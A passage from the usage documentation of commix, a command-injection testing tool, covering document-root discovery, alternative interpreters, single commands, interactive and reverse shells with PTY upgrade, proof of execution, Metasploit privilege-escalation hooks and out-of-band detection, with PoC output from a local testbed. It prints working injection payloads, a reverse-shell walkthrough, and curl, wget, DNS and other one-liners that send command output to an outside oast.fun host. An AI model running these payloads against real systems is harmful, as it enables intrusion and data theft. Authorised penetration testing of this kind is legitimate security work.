>   now to look as though it were in use. Use `--flush-session` to test a new one of these instead.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --web-root="/var/www/html"
```

**PoC (with the container's real document root `/var/www/commix-testbed.com/public_html`):** commix asks before trying the file-based technique against the named root, and the results-based point is still found regardless of the answer:
```text
Due to the provided '--web-root' option, do you want to proceed with the (blind) file-based injection technique? [y/N] N
[info] GET parameter 'addr' appears to be injectable via results-based classic command injection technique.
```

**PoC of the stored-session conflict (same target, `--technique=F`):** a first run stores the file-based finding against the real document root. Resuming it with a different `--web-root` drops that finding and detects it again fresh, against the directory just given, instead of silently replaying the old one:
```text
[warning] The stored session was found using the document root '/var/www/commix-testbed.com/public_html/', which differs from the '--web-root' value provided now ('/var/www/commix-testbed.com/public_html/__altroot'). Forcing a fresh detection of the file-based technique to use it.
Do you want to use a random file 'ZBBMWM.txt' to receive the execution output? [Y/n] Y
[payload] ;echo ZBBMWM >/var/www/commix-testbed.com/public_html/__altroot/ZBBMWM.txt;
```

### Choosing a document root when none is given
Where no `--web-root` is named and the recognised web server's own default does not hold up, commix no longer asks for a single directory outright - it works through a short sequence first, each step cheaper than the next:

1. **Checked against the target**, if the document root was already guessed from the server's banner - the guess is tried as is before anything is asked.
2. **Asked of the target**, where a technique whose output comes back - results-based, or code injection through [`--eval`](https://github.com/commixproject/commix/wiki/Usage#test-for-code-injection) - is already confirmed on the parameter. On a Windows target, time-based and boolean-based injection also ask, once confirmed, since a run that stops at one of them would otherwise still be asked for a directory. The directory the script runs in is one command away, and the URL says how far under the document root that script sits, so the root is what is left of the one with the other taken off its end. An answer the target gives about itself beats any candidate. Over the results-based technique it costs a single request; over the time-based or boolean-based technique the answer is read by timing or yes/no, which takes minutes on a long path (about 9 minutes for `C:\AppServ\www\` on the test target) - asked only where the document root is actually needed, so a run that never reaches the file-based technique never pays for it. On a Unix target the time-based and boolean-based techniques do not ask, and the menu in step 4 is shown as before. Where the two do not line up - an alias, a rewrite, a script reached by a path it is not stored under - nothing is taken from it and the steps below run as they would have.
3. **Derived from a leaked path**, if the target's own front page has already printed an absolute file path of its own (a PHP warning, a stack trace). The path is cut at a generic document-root directory name such as `public_html`, `htdocs`, `www` or `wwwroot`, or at the target's own hostname where the root is named after it; failing both, the URL's own path is taken off the end of it, which leaves the root the same way the script's directory does above. A Windows path is read with its drive letter and handed back written the way the target writes its own.
4. **A four-choice menu**, once none of the above holds:
   ```text
   [1] Common location(s)
   [2] Custom location(s)
   [3] Custom directory list file
   [4] Brute force search
   ```
   `[1]` tries a short built-in list of common document roots for the target's operating system (`/var/www/html`, `/var/www`, `C:\inetpub\wwwroot`, and the like). `[2]` reads a comma-separated list typed in on the spot. `[3]` reads one absolute path per line from a file. `[4]` builds every combination of a wider set of root names under common parent directories - virtual-host layouts and macOS among them - and tries them in turn. Whichever list is chosen, every candidate directory in it is tried before commix gives up on the document root and falls back to a temporary directory instead - the same fallback [`--failed-tries`](https://github.com/commixproject/commix/wiki/Usage#set-max-number-of-failed-attempts) governs.

[`--answers`](https://github.com/commixproject/commix/wiki/Usage#predefine-answers-to-interactive-questions) matches this menu the same way it matches any other free-text prompt commix shows - by a substring of the question and its options, e.g. `--answers="directory paths=/var/www/html,/srv/www"` for choice `[2]`.

**PoC (`--batch`, no `--web-root`, against a page whose output comes back):** the results-based technique is confirmed first, so the root is asked of the target rather than chosen from a list - no menu, and the file is written to the document root the target itself named:
```text
[info] Testing the file-based blind command injection technique, please wait...
[info] Retrieved the web server document root: '/var/www/commix-testbed.com/public_html/'.
[info] Attempting to create a file in a writable directory for execution output.
Do you want to use a random file ('MAFBIA.txt') to receive the execution output? [Y/n] Y
Do you want to use the URL 'http://localhost:8080/MAFBIA.txt' to receive the execution output? [Y/n] Y
[info] Continue testing the file-based blind command injection technique, please wait... (done)
[info] GET parameter 'addr' appears to be injectable via file-based blind command injection technique.
```

**PoC (`--batch`, no `--web-root`, against a page that answers with nothing):** this scenario throws its output away, so no technique that could carry the question is confirmed and nothing is leaked either - the menu is shown, and `--batch` picks the default, `[1]`:
```text
[info] Testing the file-based blind command injection technique, please wait...
[warning] Unable to automatically retrieve the web server document root.
What do you want to use for the writable directory?
[1] Common location(s) ('/var/www/html/', '/var/www/localhost/public_html/', '/var/www/localhost/', ..., 10 total) (default)
[2] Custom location(s)
[3] Custom directory list file
[4] Brute force search
> 1
[info] Attempting to create a file in common location(s) for execution output.
Do you want to use a random file ('GDYBKQ.txt') to receive the execution output? [Y/n] Y
[info] GET parameter 'addr' appears to be injectable via file-based blind command injection technique.
```

Where none of the directories in the chosen list can be written to, every one of them is tried before commix gives up on the document root and offers a temporary directory instead.

### Use an alternative interpreter for payloads
Option: `--interpreter=INTERPRETER`

This option builds both detection and exploitation payloads with an alternative interpreter instead of native OS shell syntax. This is particularly useful when the default system shell is restricted or unavailable. Currently, commix supports `Python`, named either way round - `--interpreter="py"` and `--interpreter="python"` are the same, as they are for [`--eval`](https://github.com/commixproject/commix/wiki/Usage#test-for-code-injection). By leveraging the `Python` interpreter, which is commonly present on many systems, commix can bypass certain command execution limitations imposed by security controls or system configurations.

> [!NOTE]
> - Before using this option, ensure that the target system has `Python` installed and accessible.
> - The alternative interpreter paths are experimental and are not supported by every technique.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/interpreter.php?addr=127.0.0.1" --interpreter="python"
```

**PoC:** this scenario denylists `$((` and a backtick -
exactly the notation commix's own arithmetic proof otherwise relies on - and lets everything else
through unchanged. `--interpreter=python` routes the proof through `python3 -c` instead, and all
four techniques confirm (the time-based and file-based payloads join `import time` and
`time.sleep(...)` with a carriage return, shown as `\r`):
```text
Identified the following injection point(s) with a total of 72 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Results-based
 * Type: Classic command injection
 * Payload: 127.0.0.1;python3 -c "print('NMRYFM'+str(int(22+78))+'NMRYFM'+'NMRYFM')";

 * Technique: Boolean-based
 * Type: Blind command injection
 * Payload: 127.0.0.1;YUSF=$(printf OWNJLY);if [ ${#YUSF} -eq 6 ];then printf KEKMJO;fi;

 * Technique: Time-based
 * Type: Blind command injection
 * Payload: 127.0.0.1|[ 6 -ne $(python3 -c "print(len('APDWNY'))") ] ||$(python3 -c "import time\rtime.sleep(0)") |$(python3 -c "import time\rtime.sleep(5)")|cat>/dev/null||:

 * Technique: File-based
 * Type: Blind command injection
 * Payload: 127.0.0.1|$(python3 -c "f=open('/var/www/commix-testbed.com/public_html/JCBUXH.txt','w')\rf.write('JCBUXH')\rf.close()\r")|cat>/dev/null||:
```

### Execute a single OS command on the target and show output
Option: `--os-cmd=COMMAND`

This option instructs commix to execute a single operating system command on the target if a command injection vulnerability is confirmed. Rather than launching an interactive shell, it performs one-off command execution and displays the command output directly in the console. 

On a `cmd.exe` target the command cannot carry a double quote. It is written into the `for /f`
clause the output is read back through, and a quote of its own closes that clause rather than
reaching the shell, so the command never runs - doubling it, escaping it with a caret and writing
the clause in its backquoted form were each tried against a `cmd.exe` and none of them carries it.
commix says so rather than reporting an empty answer. A single quote is carried perfectly well; a
caret is not, cmd.exe reading it as its own escape character and dropping it.

It can be useful for:
- Quickly verifying exploitability of a suspected injection point.
- Extracting specific data (e.g., file contents, system info) in a non-interactive manner.
- Reducing noise during stealthy testing or proof-of-concept phases.

> [!NOTE]
> - Output is limited to that of a single command.
> - Some complex commands requiring interactive input or long execution may not behave as expected.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --os-cmd="uname -a"
```

**PoC:**
```text
[info] Executing operating system command: 'uname -a'.
Execution output: 'Linux b43589606d43 6.12.76-linuxkit #1 SMP Fri Apr 17 14:56:37 UTC 2026 x86_64 x86_64 x86_64 GNU/Linux'
```

> [!NOTE]
> - The command is run every time, also where an earlier run stored its output; enumeration and file reads resumed from the session say that they were.

### Prompt for an interactive command shell
Switch: `--os-shell`

This option opens an interactive pseudo-terminal on the target once a command injection vulnerability is confirmed, instead of executing a single command and exiting. The shell starts in the `os_shell` mode and can switch to the reverse and bind TCP modes, as described in [Getting shells](Getting-shells).

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --os-shell
```

**PoC:** once the point is confirmed, the interactive shell starts in `os_shell` mode - a scripted `whoami` then `quit` through it shows the prompt and a command actually running:
```text
[info] Enabling the command shell (type '?' for help).
[info] Selected (default) mode: 'os_shell'.
commix(os_shell) >
Execution output: 'www-data'
commix(os_shell) >
```

### Upgrade a reverse/bind shell to a full PTY
Switch: `--pty`

> [!IMPORTANT]
> `--pty` does nothing by itself in `os_shell` mode - `os_shell` sends each command as its own HTTP request through the injection point, with no persistent connection to upgrade. It only applies once you switch to **`reverse_tcp` or `bind_tcp` mode** and the **built-in handler** (not Metasploit, not an external `nc`) catches that session. Adding `--pty` alongside `--os-shell` on the command line is not enough on its own - see the walkthrough below for the commands that actually reach it.

This option takes the built-in handler's own reverse/bind TCP relay (a plain, non-Meterpreter shell - netcat, PHP, Perl, Python, Ruby, socat) and upgrades it from a line-buffered pipe into a real interactive terminal. The instant the session opens, commix sends a chain of `python3`/`python` + `pty.spawn('/bin/bash')`/`pty.spawn('/bin/sh')` attempts over the socket (whichever exists on the target wins), then puts the local terminal into raw mode and relays bytes straight through - full job control, tab-completion, command history, and a working `vim`/`less`/`top` on the other end, the same as a direct SSH session.

Because Ctrl-C now reaches the remote shell instead of interrupting commix, **Ctrl-] (telnet's own escape byte)** ends the session and returns to commix. It is Unix-target only - there is no `pty` module on Windows for the upgrade command to use - and it falls back to the plain line-buffered relay (with a warning, not an error) on a Windows target or where this end has no real POSIX terminal to put into raw mode.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --os-shell --pty
```

**Reaching it, once `os_shell` opens** (the part that actually matters - everything up to here only carries the switch through to where it is used):
```text
commix(os_shell) > use reverse_tcp
commix(reverse_tcp) > set LHOST 10.10.14.5
commix(reverse_tcp) > set LPORT 4444
commix(reverse_tcp) > set payload python
commix(reverse_tcp/python) > run
Do you want to use the built-in handler to catch this shell (instead of an external listener)? [y/N] y
[info] Started reverse TCP handler on 10.10.14.5:4444.
[info] Session opened (10.10.14.5:4444 -> 203.0.113.9:51514).
[info] Upgraded to a full PTY ('--pty'). Ctrl-] ends the session and returns here.
```
`use bind_tcp` instead of `reverse_tcp` reaches the same upgrade the same way, against `set RHOST`/`set LPORT` on the target's own listener.

**Mechanics verified with a simulated connection** (a real `socket.socketpair()` standing in for the network link, a background thread standing in for the remote shell, a pipe standing in for stdin - no real target was available to type into interactively here):
```text
[info] Upgraded to a full PTY ('--pty'). Ctrl-] ends the session and returns here.
REMOTE SAW UPGRADE CMD: python3 -c "import pty; pty.spawn('/bin/bash')" 2>/dev/null || python3 -c "import pty; pty.spawn('/bin/sh')" 2>/dev/null || python -c "import pty; pty.spawn('/bin/bash')" 2>/dev/null || python -c "import pty; pty.spawn('/bin/sh')" 2>/dev/null
REMOTE SAW TYPED COMMAND: whoami
```
Typed input reached the simulated remote byte-for-byte, its output reached local stdout byte-for-byte, and Ctrl-] cleanly ended the relay thread.

> [!NOTE]
> - Only the built-in handler's own relay can be upgraded - a Meterpreter session already has its own (better) terminal handling through Metasploit, and an external listener (`nc`) is not commix's connection to upgrade.
> - The remote shell has no backgrounding of its own: there is one socket, so ending the session with Ctrl-] ends the remote shell too, the same as closing the connection any other way.

### Force OS detection to Windows or Unix/Linux for tailored payloads
Option: `--os=OS`

This option manually sets the target's operating system to either `Windows` or `Unix-like` (case-insensitive; `Unix` is accepted too). It overrides Commix’s automatic OS detection and tailors payloads, encodings, and command syntax based on the specified platform. Setting the correct OS improves payload accuracy, reliability, and effectiveness, especially in command execution and post-exploitation phases. 

It can be useful when:
- The automatic detection is inconclusive or fails due to limited response feedback.
- You already know the target OS based on reconnaissance or headers.
- You want to bypass detection entirely for faster or stealthier testing.

> [!NOTE]
> - Left unset, commix works the operating system out from a probe of each shell, `POSIX` and
>   `cmd.exe` both being tried. A server banner or `X-Powered-By` header that names one only decides
>   which is tried first, since it describes what answers HTTP rather than the shell the command runs
>   in, and it is not stored for the next run. A banner names Windows where it contains `Microsoft`, `Windows`
>   or `Win32`/`Win64` as a whole word; a word that only contains `win` (`Darwin`, for example) does not. Where no probe answers, the question is put to you,
>   naming what the banner suggested; answering "no" carries both shells through the run, and naming
>   one tests that shell alone.
> - When unsure, run commix without this option first and review the detected OS - if misidentified, re-run with `--os` manually set to ensure correct payload behavior.
> - Nothing overrules this value silently. Where a payload that executed points at the other operating system, commix says so and asks whether to carry on with the one you named or with the one it found; under `--batch` the one it found is kept. A server banner never overrules it.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --os="Unix"
```

**PoC (with `-v1`):** what the run settled on, said once before any payload is built:
```text
[debug] The web server operating system is 'ubuntu' (Unix-like).
```

### Prove exploitation of the injection point(s) found
Switch: `--proof`

A run reports an injection point because a payload behaved the way an injectable parameter would. This switch asks the question again, separately, and writes down the answer: after everything else has finished, each point found is put through an experiment of its own, and the outcome is printed and saved to `proof.txt` beside the run's other output.

The experiment is a value the target cannot have known in advance - two seven-digit numbers drawn at random after the scan started - which the target is asked to add together. A number that large is in no page, no cache and no reflection, so only something that executed could return it. How it is asked depends on what the technique can carry back:

- A technique that returns output is asked for the sum directly and must return it.
- A technique that answers through a delay cannot return anything, so it is asked twice: whether the sum equals the right answer, and whether it equals one more than the right answer. Only a target that is working the sum out answers slowly to the first and quickly to the second.

Each entry records the challenge, what was sent, what came back, what the unmodified page contains (so an answer that was simply on the page anyway is caught), the requests and time spent, and a verdict:

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --proof
```

**PoC:** with all four techniques detected on the same parameter, `--proof` re-verifies each one separately and prints (and saves to `proof.txt`) an entry per technique:
```text
Proved exploitation of the following injection point(s):
 * Target: http://localhost:8081/scenarios/regular/GET/classic.php?addr=127.0.0.1
 * Back-end: Unix-like
 * Verified: 2026-09-28 14:15:54
 * Parameter: addr (GET)
 * Technique: Results-based
 * Challenge: The target must work out 3012516 + 6616933 = 9629449, drawn at random after the scan started.
               (the product is in no page, cache or reflection - only something that executes could return it.)
               sent: echo XZNABL$((3012516+6616933))XZNABL
               answered: XZNABL9629449XZNABL
               spent: 1 request, 0.02s
 * Control: The unmodified page does not contain the answer. (CONFIRMED)
             unmodified request: 0.017s on average over 30 samples.
 * Verdict: The target executed what was sent and returned the result. (PROVEN)
 * Parameter: addr (GET)
 * Technique: Boolean-based
 * Challenge: The target must work out 9366005 + 7976775 = 17342780, drawn at random after the scan started.
               (the product is in no page, cache or reflection - only something that executes could return it.)
               sent: echo OCHMYV$((9366005+7976775))OCHMYV
               answered: OCHMYV17342780OCHMYV
               spent: 150 requests, 4.21s
 * Control: The unmodified page does not contain the answer. (CONFIRMED)
             unmodified request: 0.017s on average over 30 samples.
 * Verdict: The target executed what was sent and returned the result. (PROVEN)
 * Parameter: addr (GET)
 * Technique: Time-based
 * Challenge: The target must work out 6111672 + 6585678 and answer whether it is 12697350, drawn at random after the scan started.
               (the delay is the answer: held back where the product matches, returned at once where it does not.)
               matches: 5.04s
               does not: 0.06s
               (one request each, timed the way every other request in the run is.)
               spent: 2 requests, 5.10s
 * Control: unmodified request: 0.017s on average over 30 samples.
 * Verdict: The target worked out the value and answered it through the delay. (PROVEN)
 * Parameter: addr (GET)
 * Technique: File-based
 * Challenge: The target must work out 9323913 + 2603242 and answer whether it is 11927155, drawn at random after the scan started.
               (the delay is the answer: held back where the product matches, returned at once where it does not.)
               matches: 3.04s
               does not: 0.06s
               (one request each, timed the way every other request in the run is.)
               spent: 2 requests, 3.11s
 * Control: unmodified request: 0.017s on average over 30 samples.
 * Verdict: The target worked out the value and answered it through the delay. (PROVEN)
```

> [!NOTE]
> - A point that cannot be proved is reported as `NOT PROVEN` rather than dropped - the finding stands, but it is not evidence on its own. Where a WAF/IPS was met, that is said too, since a blocked output channel looks the same as no execution.
> - This is written to be handed to somebody who was not there: it names the target, the parameter, the back-end, the time, and what makes the answer impossible to fake.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --os="Windows"
```

**PoC (a Unix-like target):** exactly the mismatch the NOTE above describes - commix names both operating systems and asks which to settle on, and under `--batch` keeps the one it found:
```text
[warning] Identified a different operating system (i.e. 'Unix-like') than the one you defined (i.e. 'Windows').
How do you want to proceed? [(K)eep the identified 'Unix-like'/(f)orce the defined 'Windows'/(q)uit] K
```

### Specify MSF installation path
Option: `--msf-path=PATH`

This option sets the absolute installation path of the [`Metasploit Framework (MSF)`](https://github.com/rapid7/metasploit-framework), enabling commix to interface with MSF's post-exploitation capabilities. When correctly configured, commix can invoke MSF modules to facilitate tasks such as session management, privilege escalation, or establishing reverse shells once a successful injection has been confirmed. This integration is especially valuable in advanced exploitation workflows, providing a seamless bridge between vulnerability detection and active exploitation within the MSF ecosystem. 

It can be useful for:
- Leveraging MSF's payloads and listeners directly from commix.
- Automating post-exploitation steps once a shell is obtained.
- Aligning with red team tools and methodologies.

> [!NOTE]
> - MSF must be properly installed and accessible at the specified path.
> - Permissions may be required to execute MSF commands or modules from commix.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --msf-path="/opt/metasploit-framework"
```

### Suggest local privilege-escalation exploits
Switch: `--priv-esc`

This option applies to a Meterpreter bind or reverse shell (`bind_tcp`/`reverse_tcp`'s `meterpreter/php` and `meterpreter/python` modules, on either transport, and the `web_delivery`-based ones `--os-shell` offers for PHP, Python and Windows). It adds one line to the `.rc` resource file commix already writes for `msfconsole`: `set AutoRunScript post/multi/recon/local_exploit_suggester` - Metasploit's own supported way to run a post module against a handler's session the instant it opens. Without it, the operator has to notice the session, background it, and wire up the suggester by hand; with it, that happens automatically, every session, with nothing typed.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --os-shell --priv-esc
```

**The `.rc` file this writes** (`msfvenom` stubbed to show the real code path, since no Metasploit install is available to verify this one live - everything downstream of the file itself is unverified against a real session):
```text
use exploit/multi/handler
set payload php/meterpreter/reverse_tcp
set lhost 10.10.14.5
set lport 4444
set AutoRunScript post/multi/recon/local_exploit_suggester
exploit
```

> [!NOTE]
> - Only meterpreter payloads carry a session Metasploit's post modules can attach to - a plain (non-Meterpreter) bind/reverse shell gets no `AutoRunScript` line, since there is nothing for one to run against.
> - Confirmed to write the same line for both `bind_tcp` and `reverse_tcp`'s meterpreter payloads - the two generators share this function.

---

### Use an out-of-band channel

Switch: `--oob`

This switch tells commix to confirm and exploit injection points over an out-of-band (OAST) channel instead of the HTTP response. The payload makes the target reach out to a server commix is listening on, so a vulnerability is proven by the interaction that arrives rather than by anything the application returns.

It is the answer to injection points that produce no output and no reliable timing signal, and it applies to command injection, dynamic code evaluation, and the Shellshock module alike.

Command output travels back over the same channel: in a single request where the target has an HTTP client, or hex-encoded across DNS labels where a name lookup is all that leaves the host - either way far fewer requests than the time-based technique, which spends several per character.

Each payload also carries a sum for the target to work out, and the result has to come back for the finding to count. An interaction on its own only shows that something reached the server, which a filtering appliance fetching URLs out of a parameter would do just as well; a shell that actually ran the command returns the sum's result.

The channel backs the heuristic test as well. The results-based heuristic reads its answer out of the response, so it cannot see the very points this switch exists for - without `--oob` such a parameter is reported as probably not injectable, and with `--smart` it would be skipped altogether.

> [!NOTE]
> - The channel is opt-in, because by default it involves a public third-party server. Use `--oob-server` to keep everything in-house.
> - Left unset, commix registers against the public `oast.fun` first and, if that one does not answer, against five more public `interactsh` servers in turn (`oast.pro`, `oast.live`, `oast.site`, `oast.online`, `oast.me`) before giving up.
> - Supplying any other `--oob-*` option turns the channel on by itself.
> - The target needs a way out. On Unix-like systems commix tries `curl`, `wget` and `python`, plus a name lookup (`nslookup`, falling back to `getent hosts`, `host` and `ping`, since none of them is present everywhere). Windows targets try `curl.exe` (shipped in System32 since Windows 10 1803), a name lookup, and `powershell` - `certutil` is deliberately left out, as it blocks for over a minute per request.
> - Both kinds of client are tried, and the one that carries output back whole is preferred: an HTTP client wins when it reaches the server, and the name lookup is the fallback for a host that lets nothing else out. The finding names the channel it came back over, e.g. `out-of-band (over DNS) blind technique`.
> - A name lookup carries command output too - hex-encoded, a chunk to a label, numbered so the pieces can be put back in order - so `--os-shell` works over DNS alone.
> - `--interpreter=python` says the target has Python, so that client is tried first.
> - Payloads use the same scheme the server is reached on, so command output is not sent in the clear unless `--oob-server` names a plain-HTTP server. Use `--oob-scheme` where the target's own TLS or egress rules call for the other one.

```bash
python commix.py --url="http://commix-testbed/scenarios/stateful/oob.php?addr=127.0.0.1" --oob
```

**PoC (live against the public `oast.fun` server):** `stateful/oob.php` backgrounds the command and
always answers `Queued.` regardless of what was sent - results-based and time-based both fail here
by construction, which is what makes it the scenario actually worth running this switch against
(not re-verified in this pass, since reaching the public server means leaving the local testbed):
```text
[info] Using out-of-band 'oast.fun' interactsh server. Use '--oob-server' for a self-hosted one.
[info] GET parameter 'addr' appears to be injectable via out-of-band (HTTPS) blind command injection technique.
Identified the following injection point(s) with a total of 12 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Out-of-band (HTTPS)
 * Type: Blind command injection
 * Payload: 127.0.0.1;wget -qO- https://72a0aal1zqvb09mbbob0xc0yiu2p9ufiu.oast.fun/RFEDZI$((7577+9175))RFEDZI;
```

### Self-hosted out-of-band server

Option: `--oob-server=OOB_SERVER`

This option points commix at your own interactsh server instead of the public one, so that neither the payloads nor the recovered command output pass through infrastructure you do not control. The payload domain is taken from the server itself, and the scheme may be omitted.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --oob-server="oob.yourdomain.com"
```

### Out-of-band server authentication token

Option: `--oob-token=OOB_TOKEN`

This option supplies the authentication token of a self-hosted out-of-band server that requires one.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --oob-server="oob.yourdomain.com" --oob-token="SECRET"
```

### Out-of-band client

Option: `--oob-transport=OOB_TRANSPORT`

This option pins the client the payload uses to reach the out-of-band server, instead of letting commix try them in turn. Accepted values are `curl`, `wget`, `python`, `php`, `ruby`, `openssl` and `dns` on Unix-like targets, and `curl`, `dns` and `powershell` on Windows ones.

It is worth setting when the target's egress is already known: `--oob-transport=dns` skips the HTTP clients on a host that only resolves names, and naming an HTTP client skips the rest of the sweep. With a client pinned, commix draws no conclusion about the others, so it does not report them as unreachable. A pinned client holds for every parameter and every target of the run; without one, each parameter is swept over every client on its own, since the client one parameter answered over says nothing about which one reaches back from the next.

> [!NOTE]
> - `php` and `ruby` are not tried on every boundary of the sweep the way the others are. A boundary does not change whether a target has a client, and a client tried on each one costs a request every time - so they are asked once a boundary is already confirmed, where a target that has none of the usual clients still needs something that carries output back whole rather than a name at a time. Naming one here asks for it outright.
> - `php` is worth reaching for on exactly the targets this tool is usually pointed at: the application is already running PHP, so the interpreter is often there when `curl`, `wget` and `python` are not. It needs the `php` command-line binary, which is a separate package from the module the web server runs.
> - `ruby` reaches an HTTPS server without a client in front of it, since `net/http` speaks TLS itself. It is the less likely of the two to be installed on a server, so it is tried after `php`.
> - `openssl` is the client of last resort, for a host carrying no HTTP client and no interpreter at all - and unlike a raw socket it speaks TLS, so an HTTPS server is still in reach. It writes the request onto the connection itself, counting the output first so the length header can precede the body. Because `s_client` opens a TLS connection and has no plaintext mode, it is only offered where the server is reached over HTTPS - against an [`--oob-scheme`](https://github.com/commixproject/commix/wiki/Usage#out-of-band-scheme) of `http` it would hand a handshake to a port that speaks none, so it is left out.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --oob --oob-transport="dns"
```

**PoC:** the HTTP clients are skipped, and the payload carries the sum back through a name lookup instead:
```text
[info] GET parameter 'addr' appears to be injectable via out-of-band (DNS) blind command injection technique.
Identified the following injection point(s) with a total of 10 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Out-of-band (DNS)
 * Type: Blind command injection
 * Payload: 127.0.0.1;nslookup 2qmfcylkyx2l58rewue7xjsdazgxqjtqq.oast.fun;getent hosts 2qmfcylkyx2l58rewue7xjsdazgxqjtqq.oast.fun;host 2qmfcylkyx2l58rewue7xjsdazgxqjtqq.oast.fun;ping -c1 2qmfcylkyx2l58rewue7xjsdazgxqjtqq.oast.fun;
```

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --oob --oob-transport="php"
```

**What each client sends.** Two shapes matter. The first proves a command ran: the URL carries a sum the shell works out before the client is handed the string, so an appliance that merely replays a URL it found in a parameter is told apart from a target that really executed something. Over HTTPS the clients that check certificates are told not to, since a target reached that way rarely has a store to check against and failing on it would cost the whole transport:

```text
php -r "file_get_contents('https://<token>.oast.fun/TAG$((1000+337))TAG',false,stream_context_create(array('ssl'=>array('verify_peer'=>false,'verify_peer_name'=>false))));"
```

The second carries a command's output back. These are the exfiltration payloads each client builds, for `id` against an HTTPS server:

```text
curl        (id)|curl -s --data-binary @- https://<token>.oast.fun/

wget        wget -qO- --post-data="$(id)" https://<token>.oast.fun/

python      (id)|python3 -c "import ssl,sys,urllib.request;setattr(ssl,'_create_default_https_context',
            getattr(ssl,'_create_unverified_context',None));urllib.request.urlopen(
            'https://<token>.oast.fun/',data=sys.stdin.buffer.read())"

php         (id)|php -r "file_get_contents('https://<token>.oast.fun/',false,stream_context_create(array(
            'http'=>array('method'=>'POST','content'=>file_get_contents('php://stdin')),
            'ssl'=>array('verify_peer'=>false,'verify_peer_name'=>false))));"

ruby        (id)|ruby -rnet/http -ropenssl -e "u=URI('https://<token>.oast.fun/');
            h=Net::HTTP.new(u.host,u.port);h.use_ssl=(u.scheme=='https');
            h.verify_mode=OpenSSL::SSL::VERIFY_NONE;h.post(u.request_uri,STDIN.read)"

openssl     OOBLEN=$(id);printf "POST / HTTP/1.0\r\nHost: <token>.oast.fun\r\n
            Content-Length: ${#OOBLEN}\r\n\r\n%s" "$OOBLEN"|openssl s_client
            -connect <token>.oast.fun:443 -servername <token>.oast.fun 2>/dev/null

dns         (id)|od -An -v -tx1|tr -d ' \n'|fold -w60|cat -n|tr -d ' '|tr '\t' '.'|
            xargs -I{} env H=<token>.oast.fun sh -c 'nslookup $0.$H||getent hosts $0.$H||
            host $0.$H||ping -c1 $0.$H' {}

powershell  powershell.exe -c iwr -Uri https://<token>.oast.fun/ -Method POST
            -Body (cmd /c 'whoami'|Out-String) -UseBasicParsing
```

Each is wrapped in `(...)` so a compound command sends all of its output rather than only the last part. Three of them stand apart from the rest:

- **`wget`** cannot post from standard input, so the output is substituted into the argument instead of piped.
- **`openssl`** writes the request onto the connection itself. The length header has to precede the body, so the output is counted into a variable first rather than streamed - a server is not obliged to read a body off a closed connection.
- **`dns`** has no body to put anything in. The output is hex-encoded, cut into 60-character chunks, numbered, and sent one lookup per chunk for the receiving end to put back in order - which is why it is the slowest of them, and the only one that needs more than a single request.

**PoC (the `php` client's two payloads, run against PHP 5.5.9 on the testbed host with a local listener standing in for the out-of-band server):** the sum arrives worked out rather than as written, and the command's output arrives in the body:
```text
GET /TAG1337TAG
POST / body=b'uid=33(www-data) gid=33(www-data) groups=33(www-data)\nLinux\n'
```

> [!NOTE]
> - The `php` program is written with `array()` rather than the short `[]` form, so a target running PHP older than 5.4 can read it too.

### Out-of-band scheme

Option: `--oob-scheme=OOB_SCHEME`

This option sets the scheme the payload's URL carries, `http` or `https`, independently of how commix itself reaches the server. Payloads default to the server's own scheme, which is HTTPS for the public one.

It matters where the target cannot manage TLS as the server requires it - an older Windows host whose PowerShell defaults to TLS 1.0, for instance - or where only one of the two ports is allowed out. A non-default port named in `--oob-server` is carried into the payload's URL as well.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --oob --oob-scheme="http"
```

**PoC:** the payload's URL carries `http://` instead of the server's own default `https://`, and the finding is reported as the `HTTP` channel rather than `HTTPS`:
```text
[info] GET parameter 'addr' appears to be injectable via out-of-band (HTTP) blind command injection technique.
Identified the following injection point(s) with a total of 12 HTTP(S) requests:
Parameter: addr (GET)
 * Technique: Out-of-band (HTTP)
 * Type: Blind command injection
 * Payload: 127.0.0.1;wget -qO- http://lbx2zcnplgaulz70gn2n00kgc4pbox5do.oast.fun/LOSMHW$((8507+9551))LOSMHW;
```

### Out-of-band polling interval

Option: `--oob-poll=OOB_POLL`

This option sets how many seconds commix waits between polls of the out-of-band server (default is `5`). Lowering it shortens the delay before an interaction is noticed, at the cost of more requests to the server.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --oob --oob-poll=2
```

### Out-of-band interaction timeout

Option: `--oob-timeout=OOB_TIMEOUT`

This option sets how many seconds commix waits for an interaction to arrive before giving up on it (default is `15`). Raise it for targets whose outbound traffic is slow or heavily filtered.

> [!NOTE]
> - The server is polled every two seconds while commix waits, and what the last poll before the timeout brings in is still read, so a timeout no longer than the polling interval still gets one look at the server after the payloads have gone out.

```bash
python commix.py --url="http://commix-testbed/scenarios/regular/GET/classic.php?addr=127.0.0.1" --oob --oob-timeout=30
```

---

# Detection options

Detection options control how commix identifies potential command injection vulnerabilities on the target application. These settings determine the scope, depth, and techniques used during initial testing phases, balancing thoroughness with scan efficiency. They help customize the detection process to fit various target environments and testing needs.

### Level
Option: `--level=LEVEL`

